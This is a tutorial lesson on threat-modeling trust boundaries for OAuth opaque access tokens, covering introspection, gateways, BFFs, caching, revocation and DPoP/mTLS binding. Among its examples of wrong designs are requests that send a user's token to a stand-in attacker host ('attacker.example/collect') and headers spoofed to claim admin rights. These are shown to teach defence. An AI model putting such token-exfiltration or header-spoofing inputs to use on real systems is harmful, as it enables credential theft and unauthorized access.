# Trust Boundaries

An **opaque access token** may be just a random string. When an API receives that string in an `Authorization` header, the API cannot self-infer who the user is, which service the token targets, what permissions it carries, or whether it was revoked. The API must rely on an **authoritative source of information** — typically the **Authorization Server (AS)** via **Token Introspection (RFC 7662)** — and combine it with internal authorization policies.

The critical question of **threat modeling** is not only “does the system call introspection?”, but **which trust boundaries information and decision authority cross**: from untrusted browser to BFF; from Internet to API gateway; from gateway to Resource Server (RS); from RS to AS; from token metadata to the decision to read an order; from caches to revocation state at the AS. A minor flaw at any handoff can turn a leaked token, wrong-audience token, or spoofed identity info into valid access rights.

The lesson **“Trust Boundaries”**, in the **Threat model** chapter of the **SECURITY_TOKEN_SECURITY_OPAQUE_TOKEN** module, focuses on identifying, representing, evaluating, and testing **trust boundaries** in OAuth 2.0 when using **opaque access tokens**. Related topics include comparison with JWTs, client authentication, scope, audience, expiration, revocation, introspection caching, and fault tolerance.

> **Core Message:** An “internal network” connection, a header named `X-Verified-User`, an HTTP 200 from introspection, or a token with `active: true` **does not automatically make boundary-crossing data trustworthy**. Raise trust only after authenticating the source, verifying integrity, context of use, and corresponding policy conditions.

## 1. What Is a “Trust Boundary”?

A **trust boundary** is the border between two components, administrative domains, data sources, or privilege levels holding **different trust assumptions**. Whenever data, credentials, or an authorization decision crosses that border, the receiver must determine **what must be verified before using it**.

Example:

```text
Browser (có thể bị XSS)
     |
     | Cookie session hoặc Authorization: Bearer ...
     v
BFF / API (xử lý dữ liệu có quyền)
```

The browser must never self-declare `user_id=admin` and have the BFF trust it immediately. Similarly:

```text
Resource Server
     |
     | POST /introspect, xác thực caller và TLS
     v
Authorization Server
     |
     | {"active": true, "aud": "...", "scope": "..."}
     v
Resource Server
```

The RS must confirm this is a **response from the right trusted AS**, parse types strictly, and verify `audience` and `scope` before turning metadata into a **principal** or an ALLOW decision.

### 1.1. Boundary Does Not Mean Firewall

Trust boundaries can sit:

- Between the **Internet and the API gateway**.
- Between **browser JavaScript and a server-side BFF**, even over HTTPS.
- Between **two microservices in the same VPC** having distinct identities or privileges.
- Between a **token-verifying gateway** and a **backend receiving only identity context**.
- Between an **introspection cache** and **current token state at the AS**.
- Between **token metadata** and **permissions on business data**.
- Between the **control plane** authorized to revoke tokens and the **data plane** serving requests.
- Between a token's **tenant identifier** and the **tenant data** an API intends to access.

“Same Kubernetes cluster” or “same company domain” does not erase these boundaries. Two services can carry completely different access rights and exposure levels.

### 1.2. Separating Four Types of Trust

| Trust Type | Question | Typical Evidence / Mechanism |
| --- | --- | --- |
| **Authenticity** | Was the data issued by the right component? | TLS and service identity, client authentication, valid signatures |
| **Integrity** | Was the data altered in transit? | TLS, JWS when used by profile, authenticated channels |
| **Context / Scope** | Is the data meant for this receiver and this purpose? | `iss`, audience, token type, route, tenant, scope |
| **Freshness** | Is this evidence still valid at processing time? | Fresh `active`, `exp`, cache TTL, revocation version/nonce |

A response with intact integrity yet **wrong audience** must still be rejected. A response with right issuer and audience yet **expired cache** also cannot keep granting access.

## 2. How to Start a Threat Model

Before drawing diagrams, define **scope**, **assets to protect**, **potential attackers**, **data paths**, and **ALLOW conditions**.

### 2.1. Running Example Scope

Suppose a system has:

- **Browser Dashboard** at `https://app.example`.
- **Backend for Frontend (BFF)** at `https://app.example`, storing access tokens server-side; some SPA flows may call APIs directly if permitted.
- **Authorization Server** at `https://auth.example`, issuing opaque access tokens.
- **Orders Resource Server** at `https://api.orders.example`.
- **Inventory Resource Server** at `https://api.inventory.example`.
- **API gateway** at the edge, routing requests to backends.
- **Introspection cache** at gateway or RS.
- **Token registry, refresh-token store, and grant state** owned by AS.
- **Orders authorization database** holding ownership/tenant/ACLs.

This example **does not force every deployment to have identical components**; if there is no BFF or gateway, redraw boundaries for the actual architecture.

### 2.2. Assets to Protect

| Asset | Consequence When Leaked / Altered / Misused | Control Owner |
| --- | --- | --- |
| Raw opaque access token | Holder can attempt replaying as Bearer | Client/BFF/AS; RS while processing |
| Refresh token | Can obtain more access tokens while grant stays valid | Client/BFF/AS |
| Client secret/private key/certificate | Can spoof OAuth client or sender proof | Client, vault/KMS, AS registration |
| Token metadata `sub`, `aud`, `scope`, `cnf` | Wrong identity or permission decisions if forged | AS; RS consumes over trusted channel |
| Session cookie/session ID | Can hijack BFF or web app sessions | Browser and BFF session store |
| Orders/tenant data | Leakage, unauthorized operations, or BOLA | Resource Server and data store |
| RS introspection credential | Can query token metadata or impersonate RS | RS and AS |
| Key/certificate trust configuration | Allows authenticating wrong sources/proofs | Platform/security owner |
| Cached `active: true` | Accepts revoked/expired tokens when cache is stale | Gateway/RS |
| Revocation events/deny state | Could be disabled or spoofed to cause DoS | AS/control plane/gateway/RS |
| Audit and incident metadata | Exposes sensitive data or hides attacks | Security/operations |

### 2.3. Attacker Capabilities to Assume

A practical threat model does not assume an attacker holds full system control from the start. You can model tiers:

1. **Unauthenticated Internet user**: sends requests, spoofed headers, random tokens, malicious payloads.
2. **Low-privilege valid user**: alters requests/tokens, swaps object IDs, probes other tenants.
3. **Holder of leaked Bearer token string only**: replays unexpired tokens without refresh tokens.
4. **XSS or malicious dependency in browser**: calls same-origin APIs and reads tokens if held by JS.
5. **Compromised workload/service**: reads secrets, calls internal networks, spoofs a hop if segmentation is weak.
6. **Holder of RS or control-plane credential**: tries exploiting introspection/revocation and metadata query rights.
7. **Attacker controlling DNS/proxy/incoming header**: tries steering RS to a fake AS or tricking gateway into trusting fake origins/certs.

**Attack assumptions must be stated explicitly**. Never call a typical misconfiguration a guaranteed exploit if the attacker still lacks credentials or network reachability.

## 3. Data Flow Diagram Annotated with Trust Zones

```mermaid
flowchart LR
    subgraph U["Zone A: Browser / untrusted client"]
        B["Browser UI / SPA"]
    end
    subgraph E["Zone B: Edge và web tier"]
        GW["API Gateway / TLS termination"]
        F["BFF và session service"]
    end
    subgraph R["Zone C: Protected resource tier"]
        RS["Orders Resource Server"]
        CACHE["Introspection cache"]
        DB["Orders DB / tenant ACL"]
    end
    subgraph I["Zone D: Identity / authorization tier"]
        AS["Authorization Server"]
        TS["Token + grant state"]
    end
    subgraph O["Zone E: Security control plane"]
        SEC["Risk / Revocation Control"]
    end
    B -->|"1. HTTPS session / token"| GW
    GW -->|"2. Authenticated route"| F
    GW -->|"3. Verified request/context"| RS
    F -->|"4. Bearer opaque token"| RS
    RS -->|"5. Lookup metadata"| CACHE
    CACHE -.->|"6. Introspection"| AS
    AS --> TS
    RS -->|"7. Object-level authorization"| DB
    SEC -->|"8. Revocation action"| AS
    AS -.->|"9. Cache invalidation"| CACHE
```

**Zones** merely group components by trust assumptions in the example. **Arrows** show data or decisions crossing boundaries, without guaranteeing real paths always match the diagram.

After drawing the DFD, **number each crossing** and answer:

- Who controls data before it crosses the boundary?
- Who does the receiver authenticate, and using what evidence?
- Can the receiver be reached via an alternate path/bypass?
- Where is this data **parsed**, **logged**, **cached**, **forwarded**, or converted into an ALLOW decision?
- When the authoritative source flips a decision, how are stale copies invalidated?

### 3.1. Boundary Inventory for the Example

| ID | Boundary | Data / Credentials Crossing | Minimum Controls |
| --- | --- | --- | --- |
| **TB-01** | Browser → BFF | Session cookie, CSRF evidence, user input | HTTPS, session verification, CSRF, input validation |
| **TB-02** | Browser/Client → Gateway | Access token, DPoP proof, or mTLS | TLS, token extraction, rate limits, origin policies never replace auth |
| **TB-03** | Gateway → RS | Token or verified identity context | Authenticated service channel, header sanitization, bypass protection |
| **TB-04** | BFF → RS | Bearer token matching API/audience | Destination allowlist, HTTPS, no token forwarding to arbitrary hosts |
| **TB-05** | RS → AS introspection | Raw opaque token, RS credentials | Pinned/trusted AS endpoint, TLS, caller authentication, least privilege |
| **TB-06** | AS → RS metadata | `active`, `aud`, `scope`, `exp`, `cnf` | Trusted origin, schema validation, issuer/context, and freshness |
| **TB-07** | RS → authorization data | Subject, tenant, object ID, ACL | Object-level policy, tenant isolation, query scoping |
| **TB-08** | AS token store → replication/cache | Token/grant state, revocation | Integrity, authorization, consistency, TTL, propagation SLO |
| **TB-09** | Control plane → AS/RS | Revoke, block, invalidation events | Strong service identity, RBAC, idempotency, audits, anti-spoofing |
| **TB-10** | Application → logs/telemetry | Headers, URLs, metadata, errors | Credential redaction, data minimization, access controls |

In practice, each crossing can contain multiple sub-boundaries; **never skip TB-07 merely because TB-05/06 passed access token checks**.

## 4. TB-01: Browser Is Not a Trusted Backend

Browsers run on users' devices. JavaScript can be altered by XSS, extensions, third-party scripts, or users editing requests in DevTools. Hence browsers must never supply privilege claims expecting the server to trust them.

### 4.1. BFF Session Cookie and Token Store

Recommended pattern when a trusted backend exists:

```text
Browser:
  __Host-session = random session reference (HttpOnly; Secure; SameSite)
  không chứa raw OAuth access/refresh token trong JavaScript

BFF:
  session reference -> principal + OAuth token records
  token records ở server-side protected store
```

Example:

```http
Set-Cookie: __Host-session=RANDOM_SESSION_ID; Path=/; Secure; HttpOnly; SameSite=Lax
Cache-Control: no-store
```

**`HttpOnly`** reduces JS's ability to read cookies directly, yet **does not stop XSS from calling BFF APIs with the browser-sent cookie**. Session-based BFFs still need CSRF protection, authorization checks, and XSS defenses.

If an SPA holds Bearer tokens directly, the risk boundary shifts: **JavaScript can reach the token string** to attach it to `Authorization` headers. `localStorage`, `sessionStorage`, and memory differ in persistence, yet same-origin XSS scripts can still read or use the credential.

### 4.2. Client Input Is Not a Principal

Never use:

```http
GET /orders/ord-123 HTTP/1.1
X-User-Id: user-admin
X-Tenant-Id: tenant-other
X-Scope: orders.write
```

as proof of user/admin/scope, unless those headers are injected by **a trusted proxy**, sent over an authenticated channel, unforgeable by external clients, and honoring a trust contract.

**Principals must come from authenticated sources**, after which the server decides tenant, scope, and applicable policy. Never treat a query/body tenant ID as permission to access that tenant.

### 4.3. OAuth Redirects Are Another Boundary

In Authorization Code flows:

- Clients need `state` or equivalent transaction protection, **PKCE (RFC 7636)**, redirect URI validation, and issuer context.
- SPAs are public clients; a client secret hardcoded in JS **is not a secret**.
- AS must reject unregistered redirect URIs.
- Browser URLs/queries and Referer can leak if **access tokens** are passed directly via URLs.

PKCE protects **authorization code exchange**; it does not make Bearer tokens in JavaScript immune to XSS extraction.

## 5. TB-02: Internet → Gateway / Resource Server

The gateway is the first component receiving requests from untrusted zones. It can perform TLS termination, rate limiting, token extraction, introspection, route policies, or DPoP/mTLS validation. Yet **having a gateway does not mean backends behind it can trust every header from the Internet**.

### 5.1. Accept Tokens Only from Permitted Sources

An API using Bearer tokens typically accepts:

```http
GET /v1/orders/ord-123 HTTP/1.1
Host: api.orders.example
Authorization: Bearer opq_x9a...opaque-token...
```

Never casually accept `?access_token=...` in URLs for convenience because tokens leak into logs, browser history, and telemetry. Reject requests carrying **multiple conflicting credentials** instead of picking one via unclear header precedence.

### 5.2. TLS Is Insufficient If Backends Can Be Bypassed

Suppose the gateway always introspects, yet the backend exposes a port to the Internet or another namespace:

```text
Internet -> Gateway (token validated) -> Orders
       \-----------------------------> Orders (bypass)
```

If Orders trusts `X-Verified-Subject` set by a direct caller, attackers bypass all controls. Enforce **network segmentation**, gateway-to-backend authentication, spoofed-header stripping, and/or backend credential verification.

### 5.3. CORS and Trust Boundaries

**CORS** governs which browser origins may read cross-origin responses under browser policy. It **does not verify tokens** and does not block non-browser HTTP clients.

For example, a browser at `https://app.example` is allowed by CORS to call Orders API. A token with audience `https://api.billing.example` must still **be rejected by Orders**. `Access-Control-Allow-Origin` does not replace `aud`.

With cookie authentication, gateway/BFF also need **CSRF protections**, because browsers attach cookies automatically; CORS alone does not block all side-effecting requests.

## 6. TB-03: Gateway → Backend, Where Identity Headers Are Easily Spoofed

A design may centralize token validation at the gateway. Backends then receive a **verified context** instead of calling AS on every request.

### 6.1. Two Valid Security Models

**Model A — Backend self-verifies:**

```text
Gateway chỉ route / rate-limit
      |
      v
Orders nhận Bearer token
      |
      v
Orders introspect/verify theo policy của chính Orders
```

**Model B — Gateway as policy enforcement point:**

```text
Gateway xác minh token + aud/scope
      |
      v
Gateway tạo authenticated principal context
      |
      | authenticated gateway->backend channel
      v
Orders tin context vì gateway identity và integrity đã được xác minh
      |
      v
Orders kiểm tra object/tenant permission
```

Both can be valid. Danger lies in **mixing the two models**: the backend neither verifies tokens nor verifies that the identity context genuinely came from a trusted gateway.

### 6.2. Gateway Trust Contract Checklist

- Gateway **strips/overwrites** client-supplied `X-User-Id`, `X-Scopes`, `X-Verified-Token`.
- Backend **accepts calls only** from configured gateway/service identities.
- Gateway→backend channel enforces **mTLS, service authentication, or equivalent integrity protection**.
- Gateway and backend policies agree on **issuer, audience, scope, tenant**; never accept wrong scopes just because route names match.
- With DPoP/mTLS, define clearly who verifies sender proof and who passes **verified binding context**.
- Synchronize policy rollouts and block bypasses via debug/admin endpoints.
- Never trust external `X-Forwarded-Proto`, `X-Forwarded-Host` without sanitization.
- When the gateway fails, backends must never open a “shortcut” skipping authentication.

### 6.3. Illustrative Header Spoofing

Wrong:

```http
GET /v1/orders/ord-123 HTTP/1.1
Host: orders.internal
X-Verified-User: admin
X-Verified-Scope: orders.read orders.write
X-Verified-Tenant: tenant-a
```

If the backend trusts those headers alone to allow access, “verifying tokens at the gateway” is defeated by any bypass path.

Right in principle: **the backend authenticates the gateway source** with network boundaries, or **self-verifies tokens** when lacking such guarantees.

## 7. TB-04: BFF → Resource Server and Confused Deputy Risk

A **confused deputy** occurs when a privileged trusted component is tricked into using its authority on behalf of an unauthorized caller. BFFs and gateways hold access tokens and reach APIs, creating this risk.

### 7.1. BFF Must Not Be an Open Proxy

Wrong:

```http
POST /proxy HTTP/1.1
Host: app.example
Content-Type: application/json

{
  "targetUrl": "https://attacker.example/collect",
  "method": "GET",
  "attachUserAccessToken": true
}
```

If the BFF attaches tokens to browser-supplied URLs, tokens can leak to untrusted domains. This also ties to SSRF.

Right:

- Enforce a **destination allowlist** by service name, never arbitrary browser hostnames.
- Map BFF route → **expected audience** → scope/authorization policy.
- Never forward Bearer tokens across redirects to hosts outside trust policies.
- Never blindly forward raw `Cookie`/`Authorization`/`X-Verified-*` headers from browsers into backends.
- Backends continue enforcing resource permissions.

### 7.2. Audience Creates a Boundary Between Resource Servers

An Orders API token:

```json
{
  "active": true,
  "aud": "https://api.orders.example",
  "scope": "orders.read"
}
```

cannot be sent to Billing API simply because the same AS runs both. `audience` constrains **the intended token recipient**. Scope is **operation permissions**, not a substitute for audience.

When calling another API is needed, consider **resource-specific tokens** or **OAuth 2.0 Token Exchange (RFC 8693)** per policy. Never let BFF edit metadata or inject `X-Audience: billing` to turn an Orders token into a Billing token.

## 8. TB-05: Resource Server → Authorization Server Introspection

This boundary is characteristic of **opaque tokens**: the RS receives a credential from the client, yet must send the token to another system to learn its state and metadata.

### 8.1. Standard Introspection Request

```http
POST /oauth2/introspect HTTP/1.1
Host: auth.example
Authorization: Basic <resource-server-credentials>
Content-Type: application/x-www-form-urlencoded
Accept: application/json

token=opq_x9a...opaque-token...&token_type_hint=access_token
```

What the RS must know from **trusted configuration**:

- **Which AS/issuer** is authoritative for tokens the RS accepts?
- What is the trusted **introspection endpoint URL**?
- Which **credential/client authentication** did the AS issue to the RS?
- What is the **audience/resource context** of the introspection request?
- How are **TLS trust and hostname verification** enforced?
- What are the timeout, retry, response size, schema, cache, and fail-closed policies?

### 8.2. Never Let Tokens or Clients Pick the Introspection URL

A dangerous SSRF/authority confusion flaw:

```text
user input: ?introspection_url=https://attacker.example/collect

RS:
   POST token=<opaque credential>
   tới URL user vừa chỉ định
```

Opaque tokens are secret credentials; sending them to a fake AS leaks them. RS must **pick the AS from trust configuration**, never from URLs or `iss` claimed by untrusted inputs.

With multiple issuers, endpoint selection requires **configured, controlled, and verified routing**, such as namespaces mapped by a trusted gateway. Never extract an arbitrary prefix from a token and turn it into a network hostname.

### 8.3. Introspection Credentials Are Also Secrets

The RS may use client authentication (client secret, mTLS, `private_key_jwt`...) to call the AS. That credential must:

- Live in an appropriate secrets manager/vault.
- Never be logged or sent to clients.
- Hold least privilege to introspect only necessary tokens/APIs.
- Have rotation procedures and auditing.
- Never be shared indiscriminately across all RSs so compromising one exposes metadata across all systems.

Having permission to **query token status** does not imply permission to **revoke tokens, mint tokens, or read full user profiles**.

## 9. TB-06: Introspection Metadata → Authorization Decisions at RS

Under **RFC 7662**, the AS returns a JSON object containing **`active`**. `active` is a **boolean** and is mandatory in successful introspection responses.

Example:

```json
{
  "active": true,
  "token_type": "Bearer",
  "client_id": "dashboard-app",
  "sub": "user-42",
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "exp": 1893456000
}
```

The RS must verify:

1. Response arrives from a **trusted AS over a protected channel**, not an arbitrary callback/HTTP endpoint.
2. Valid HTTP status **does not automatically mean token active**.
3. `active` must be **JSON boolean `true`**, never string `"true"` or number `1`.
4. Audience identifier matches **Orders API** exactly.
5. Scope contains the **complete permission element** `orders.read`, not a substring.
6. Lifetime, token type, and mandatory policy fields are verified.
7. If sender-constrained, `cnf` metadata and matching proof/certificate exist.
8. Thereafter, the RS still verifies **principal, tenant, and object ownership/ACLs**.

### 9.1. Why Is `active: true` Not Enough?

Suppose Orders receives:

```json
{
  "active": true,
  "aud": "https://api.billing.example",
  "scope": "orders.read"
}
```

If the RS checks only `active` and `scope`, it might **accept a token issued for another API**. Reject for wrong audience.

Another case:

```json
{
  "active": true,
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "sub": "user-42"
}
```

Client requests `GET /orders/ord-999`, yet `ord-999` belongs to `user-99` or another tenant. The token is still **insufficient**: object authorization must check it.

### 9.2. Introspection Failures Are Not `active: false`

| Scenario | Exact Meaning | Safe Behavior |
| --- | --- | --- |
| HTTP 200, `active: true` | AS evaluates token active in context | Proceed to remaining checks |
| HTTP 200, `active: false` | Token inactive per AS | Reject token |
| HTTP 200, JSON missing `active` | Schema/contract error | Deny access |
| HTTP 200, `active: "true"` | Wrong type | Deny access |
| HTTP 401/403 from introspection | RS caller failed auth/authz or integration bug | Deny access; operational alert |
| HTTP 5xx/timeout/TLS failure | No fresh verification result | Policy-valid cache or fail closed |
| Mandatory `aud`/`scope` missing | Insufficient metadata for policy | Deny access |
| Result from unknown issuer | Wrong authority source | Reject |

**Never treat dependency errors as proof a token was revoked**, and certainly never flip them to `active: true` for availability. Returning **503 Service Unavailable** may fit when AS faults prevent verification, instead of a 401 asserting the token is invalid.

### 9.3. Normalization Is Where Many Bugs Hide

- OAuth `scope` is typically a space-delimited string; parse into a **token set**, never `includes("read")`.
- `aud` may be a string or array per profile/contract; validate AS-supported types rather than coercing arbitrary inputs to strings.
- `exp` is a Unix timestamp in **seconds**, not milliseconds.
- `active` must be an **exact boolean**.
- `sub`/`client_id` never imply admin rights unless RS/authorization policy explicitly establishes it.
- `token_type_hint` in requests is a **hint**, not proof of token type.

These steps form the **protocol for promoting metadata into trusted authorization context**.

## 10. Traditional JSON Introspection vs. Signed Introspection Responses

**RFC 7662** standardizes JSON introspection over protected endpoints. TLS and caller authentication underpin transport, yet responses are **not signed JWTs by default**.

Systems may adopt **RFC 9701 — JWT Response for OAuth 2.0 Token Introspection**. In that case, the RS must also verify the **JWT response** per profile: signature/issuer/audience/time/token type before consuming metadata.

### 10.1. Two Audience Layers Can Differ

In signed introspection responses:

- **Audience of the response JWT**: who is permitted to receive this introspection message.
- **Audience of the introspected access token**: which API is permitted to accept the access token.

If an RS verifies only the response signature and ignores the **access token's** audience, it still risks accepting another Resource Server's token.

### 10.2. Never Equate Signatures with Permissions

Even validly signed metadata can contain `active: false`, wrong `aud`, or missing scopes. **Integrity does not replace context/authorization**.

Similarly, an offline-verified JWT access token must check issuer, audience, expiry, token profile, scope, and resource rights; a valid signature never grants order-reading permission by itself.

## 11. TB-07: Token Identity → Tenant and Object Authorization

This is the boundary most commonly skipped: a valid token **does not prove** the user may read every row in the database.

Example:

```text
Token:
  sub = user-42
  aud = Orders API
  scope = orders.read

Request:
  GET /v1/orders/ord-123

Database:
  ord-123 belongs to tenant-z
  user-42 belongs to tenant-a
```

**Outcome must be DENY**, unless valid sharing/delegation rights are established by policy.

### 11.1. BOLA and Tenant Confusion

Common flaws:

- Loading an object by `orderId` and **skipping owner/tenant checks**.
- Trusting browser-supplied `X-Tenant-Id` to filter database queries.
- Using token tenant IDs **without confirming claim source/semantics** per AS–RS contract.
- Caching object authorization by `sub` while omitting `tenant` and resource/action.
- Letting an `orders.read` access token read `orders/export-all` lacking route-specific policy.
- Applying one tenant's admin rights to another tenant via shared cache keys or mappings.

### 11.2. Query Scoping and Authorization

Pseudocode:

```text
principal = verifiedTokenPrincipal(tokenInfo)

order = ordersStore.findById(orderId)
if order not found:
    return 404

if !policy.canReadOrder(
    subject = principal.subject,
    tenant = principal.tenant,
    orderOwner = order.owner,
    resourceTenant = order.tenant,
    requestedAction = "orders.read"
):
    return 403 or 404 by concealment policy

return sanitizedOrderDto(order)
```

Even better, design **tenant-aware queries** and enforce rules at domain/service layers to curb cross-tenant queries; however, query filters do not replace thorough authorization testing.

### 11.3. Scope, Role, and Object Relationships Differ

| Element | Meaning | Does Not Guarantee |
| --- | --- | --- |
| `scope=orders.read` | Grant permits read operations at API level | Reading every order |
| `sub=user-42` | Subject identifier per AS | Which records belong to user |
| `client_id=dashboard-app` | OAuth client issued the token | That the Client is an administrator |
| `aud=Orders` | Resource Server permitted to accept token | User rights on every route |
| `tenant_id` per contract | Tenant context defined by AS/RS | User access to arbitrary URL-passed tenants |
| Domain ACL/owner | Specific resource policy | Rights on other services |

This boundary must be checked **even when the gateway already verified the token**.

## 12. TB-08: Introspection Cache → Current AS State

Caching lowers latency and AS load, yet introduces a **temporal trust boundary**: cached data was once true yet may **no longer be true**.

### 12.1. Example of Token Revoked While Cache Remains Valid

```mermaid
sequenceDiagram
    autonumber
    participant C as Client / Attacker
    participant RS as Orders RS
    participant CA as Introspection Cache
    participant AS as Authorization Server
    C->>RS: Bearer T
    RS->>AS: Introspect T
    AS-->>RS: active=true
    RS->>CA: Cache T, TTL 30s
    Note over AS: AS revoke T
    C->>RS: Replay T sau 10s
    RS->>CA: Lookup
    CA-->>RS: active=true trước revoke
    Note over RS: Có thể chấp nhận stale active nếu policy cho phép
    AS-->>CA: Revocation event có xác thực (nếu hỗ trợ)
    CA->>CA: Invalidate T
    C->>RS: Replay T
    RS->>AS: Revalidate T
    AS-->>RS: active=false
    RS-->>C: 401
```

If revocation must take effect within **5 seconds**, a 30-second cache without invalidation/revalidation **is insufficient**. This is an **architectural requirement**, not merely a performance tuning knob.

### 12.2. Cache TTL Must Be Bounded by `exp`

When AS returns `exp` in metadata:

```text
remaining = max(0, exp - trustedUnixNow() - smallSkewMargin)
positiveCacheTtl = min(configuredMaxPositiveTtl, remaining)
```

If `exp` is absent from the response, RS needs a contract-bounded finite TTL or no caching on sensitive routes. RFC 7662 **does not require** AS to return `exp`.

A cached `active: true` entry **must never extend token lifetime** past known expiry, nor stay valid automatically merely because the AS errors.

### 12.3. Cache Keys Are Also Boundaries

Wrong:

```text
cache[tokenPrefix] = {"active":true,"scope":"orders.read"}
```

Token prefixes can collide; raw tokens can leak if cache keys appear in logs. An alternative:

```text
cacheKey = HMAC(internalCacheSecret, rawOpaqueToken)
         + trustedIssuerNamespace
         + introspectionCallerOrResourceContext
```

If the AS restricts metadata by caller/audience, caches must retain appropriate **lookup context**. Never treat Orders introspection metadata as allowing access at Billing.

### 12.4. Newer Denies Must Beat Older Allows

A race condition:

```text
T0: RS gửi introspection T.
T1: AS trả active=true (response chưa tới RS).
T2: AS revoke T, phát event version=42.
T3: RS nhận deny event, lưu tombstone cho T.
T4: Response active=true từ T1 đến RS.
```

If the older response overwrites the tombstone, the revoked token **“resurrects”**. Enforce **authoritative deny wins**, idempotent event handling, and version fencing where trusted versions exist.

Not every AS emits revocation events; without them, rely on short TTLs/revalidation matching risk tolerance.

## 13. TB-09: Control Plane → Data Plane

A system may have a **risk service**, **session management**, **IAM admin**, or **revocation controller** authorized to deactivate tokens.

This is an especially sensitive boundary: token revocation power can be abused for **Denial of Service** if an external Internet caller can spoof events.

### 13.1. Actions Must Have Authenticated Sources

Example internal event:

```json
{
  "eventType": "TOKEN_REVOKED",
  "issuer": "https://auth.example",
  "tokenRef": "internal-token-handle",
  "stateVersion": 42,
  "operationId": "incident-2026-0042"
}
```

This is an **illustrative payload**, not an OAuth event standard. Before trusting it:

- Authenticate the event-emitting service identity and its issuer/tenant rights.
- Protect integrity in transit or via signatures, per infrastructure.
- Check version/idempotency; drop older events.
- Prevent a low-privilege service from revoking tokens across all tenants.
- Limit blast radius and audit operations.
- Keep raw access tokens off message buses unless needed.
- Plan for delayed/dropped event delivery.

### 13.2. Revocation Is Not Just Deleting One Cache Key

**RFC 7009** defines the client interface for requesting AS token revocation. HTTP 200 may be returned even when the token does not exist or is already invalid. It **does not prove** all RSs received the revocation, nor guarantee all ASs cascade-revoke related access tokens on refresh token revocation the same way.

To build the threat model, clarify:

- Does revocation target a single token or the whole grant/refresh-token family?
- How does your specific AS cascade across related tokens?
- How are RS/gateway caches updated?
- Are revocation operations idempotent, and how are network failures retried?
- What is the maximum accepted **revoke-to-deny latency**?

### 13.3. Never Grant “Veto Power” to Unauthenticated Data

An endpoint such as:

```http
POST /security/revoke HTTP/1.1
Content-Type: application/json

{"tokenId":"target-token","reason":"suspicious"}
```

must never allow public clients to arbitrarily revoke others' tokens without authentication, authorization, tenant scoping, and anti-abuse controls. **Risk signals** are not **security-state control authority**.

## 14. TB-10: Sensitive Data → Logs, Metrics, and Operational Tools

Tokens traverse many auxiliary components:

```text
Client -> Gateway -> BFF -> RS -> AS
           |        |      |
           v        v      v
         Logs      APM    Error tracker
```

A Bearer token logged into observability systems can become an **exposed credential**, even when every primary network hop uses TLS.

### 14.1. Avoid Leaking Fields

Never record:

- `Authorization` headers containing raw tokens.
- Refresh tokens, client secrets, private keys, or session cookies.
- Query URLs containing `access_token`.
- Full DPoP proof JWTs or certificate private keys.
- Full introspection requests/responses holding unneeded sensitive data.
- Tokens inside exception strings, tracebacks, crash reports, or analytics.

Safe to record:

- Request/trace IDs, verified issuers, and client IDs per policy.
- `active/inactive` results and error category codes.
- Endpoints/routes, statuses, latencies, and cache hit/miss.
- **Internally keyed HMAC token fingerprints**, never raw tokens.
- Revocation operation IDs, event versions, and revoke-to-deny timings.
- Tenant/subject identifiers at needed granularity with RBAC and bounded retention.

### 14.2. Data Minimization Is a Trust-Boundary Control

Never pass all introspection metadata to frontends or logs simply because the AS returned it. Each downstream component should receive **only the minimum info needed for its function**. If a BFF only needs to know “permitted to view orders”, it does not necessarily need to log every token's `sub`, `scope`, `aud`, and state.

## 15. Sender-Constrained Tokens Add Another Trust Boundary

An opaque access token can still be bound to a key/certificate to mitigate replay risks from the token string alone.

### 15.1. DPoP per RFC 9449

Clients present the token alongside a DPoP proof JWT. A DPoP-bound token may be described by the AS via metadata:

```json
{
  "active": true,
  "token_type": "DPoP",
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "cnf": {
    "jkt": "BASE64URL_JWK_THUMBPRINT"
  }
}
```

The RS must:

1. Verify DPoP proof signature with the proof's public JWK and algorithm allowlist.
2. Match the **RFC 7638** JWK thumbprint against `cnf.jkt` from trusted token metadata.
3. Verify `htm`, `htu`, `iat`, `jti`, and `ath` of the access token.
4. Check nonce if required by server and prevent proof replay per policy.
5. Still verify `active`, audience, scope, and resource permissions.

**A proof validly signed by an arbitrary key is insufficient**: the key must match the **key bound to the token by the AS**. Where sender constraints are required, never fall back to Bearer when proof is missing.

### 15.2. mTLS Certificate-Bound Tokens per RFC 8705

Introspection may contain:

```json
{
  "active": true,
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "cnf": {
    "x5t#S256": "BASE64URL_SHA256_DER_CLIENT_CERTIFICATE"
  }
}
```

The RS or authorized gateway must verify the **actual client certificate authenticated by the TLS handshake**, compute the SHA-256 thumbprint of the DER leaf certificate, and match against `cnf["x5t#S256"]`. A certificate signed by a trusted CA yet with a **different thumbprint** still fails token binding.

### 15.3. Gateway Terminating TLS: Which Certificate Is Trusted?

```text
Client C1 --mTLS--> Gateway G1 --mTLS--> Orders backend
```

The backend sees **G1's certificate** on the internal link, not client C1's certificate. If the backend must check `cnf` for a C1-bound token, it must receive **verified client-certificate context** from the gateway across a protected trust boundary, or delegate binding verification to the gateway and trust its decision over a secure channel.

Never trust client-declared `X-Client-Cert`/`X-mTLS-Verified`.

### 15.4. Sender Constraints Do Not Eliminate All Risks

If attackers obtain both the token **and private key**, binding stops blocking replay. Browser XSS can invoke non-extractable keys via runtime APIs upon hijacking execution. Continue defending against XSS, protecting keys, revoking tokens, rotating credentials, and enforcing object authorization.

## 16. Multi-Issuer and Multi-Tenant: Two Dangerous Confusion Sources

An RS may be allowed to accept tokens from multiple ASs:

```text
Issuer A: https://auth-a.example
Issuer B: https://auth-b.example

Resource:
  Orders API
```

### 16.1. Issuer Confusion

If a system looks up tokens in one shared cache keyed by client-supplied prefixes or identifiers, metadata can be applied in the wrong issuer context.

Ensure:

- Issuers are **registered** and bound in trust configurations.
- Introspection endpoints/caller credentials are chosen from trusted configuration.
- Metadata is namespaced by issuer/caller, never mixing AS-A and AS-B caches.
- `sub` across two issuers **does not automatically mean the same person**.
- Never send Issuer A raw tokens to unrelated Issuer B endpoints.
- Never use an untrusted issuer simply because a client sent an `iss` header.

### 16.2. Tenant Confusion

If a system hosts `tenant-a` and `tenant-b`:

- Tenant IDs in URLs must be checked against **principal and active rights**, never trusted directly.
- Authorization caches must separate subject, tenant, action, and resource.
- A tenant A admin is not automatically a tenant B admin.
- Broad-scope service accounts still require data/tenant access policies.
- If the AS issues multi-tenant tokens, the tenant/organization contract must be clear: **which context** the token represents, how RS verifies it, and when tenant switching is required.

